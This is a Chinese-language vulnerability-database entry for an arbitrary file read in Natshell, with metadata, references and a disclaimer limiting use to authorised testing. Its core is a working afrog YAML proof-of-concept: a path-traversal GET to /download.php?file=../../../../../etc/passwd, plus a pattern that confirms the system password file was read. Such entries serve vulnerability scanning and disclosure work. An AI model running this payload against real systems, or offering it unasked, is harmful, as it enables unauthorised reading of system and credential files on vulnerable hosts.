---
title: 'natshell-arbitrary-file-read: Natshell Arbitrary File Read'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Natshell
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/natshell-arbitrary-file-read.yaml
biupoc_url: https://poc.biu.life/ti/OL7Rd88U6cmzMSUL8-uRWBlaxQcWYHAjx6XtoQzqJlC9uO9KIJtoQx6Gl2k9AiyEQvGvqwqqkUCwDChzqpJJi7xOkKM
references:
- https://github.com/shadow1ng/fscan/issues/122
- https://github.com/cqr-cryeye-forks/goby-pocs
- https://mygit.osfipin.com/release/51966753
- https://www.ddosi.org/afrog/
- https://github.com/chaitin/xray
- https://nvd.nist.gov/vuln/detail/CVE-2025-65878
---

# natshell-arbitrary-file-read: Natshell Arbitrary File Read

> 数据来源：[BiuPoC](https://poc.biu.life/ti/OL7Rd88U6cmzMSUL8-uRWBlaxQcWYHAjx6XtoQzqJlC9uO9KIJtoQx6Gl2k9AiyEQvGvqwqqkUCwDChzqpJJi7xOkKM) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Natshell
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Natshell 任意文件读取漏洞

## PoC

```yaml
id: natshell-arbitrary-file-read

info:
  name: Natshell Arbitrary File Read
  author: Print1n
  severity: high
  verified: true
  description: |-
    Natshell 任意文件读取漏洞
  tags: natshell,arbitrary-file-read
  created: 2024/07/20

rules:
  r0:
    request:
      method: GET
      path: /download.php?file=../../../../../etc/passwd
    expression: response.status == 200 && "(root|toor):[x*]:0:0:".bmatches(response.body)
expression: r0()
```

独立文件：[`pocs/2025/2025_natshell-arbitrary-file-read-natshell-arbitrary-file-read.yaml`](../../pocs/2025/2025_natshell-arbitrary-file-read-natshell-arbitrary-file-read.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/natshell-arbitrary-file-read.yaml
- https://github.com/shadow1ng/fscan/issues/122
- https://github.com/cqr-cryeye-forks/goby-pocs
- https://mygit.osfipin.com/release/51966753
- https://www.ddosi.org/afrog/
- https://github.com/chaitin/xray
- https://nvd.nist.gov/vuln/detail/CVE-2025-65878
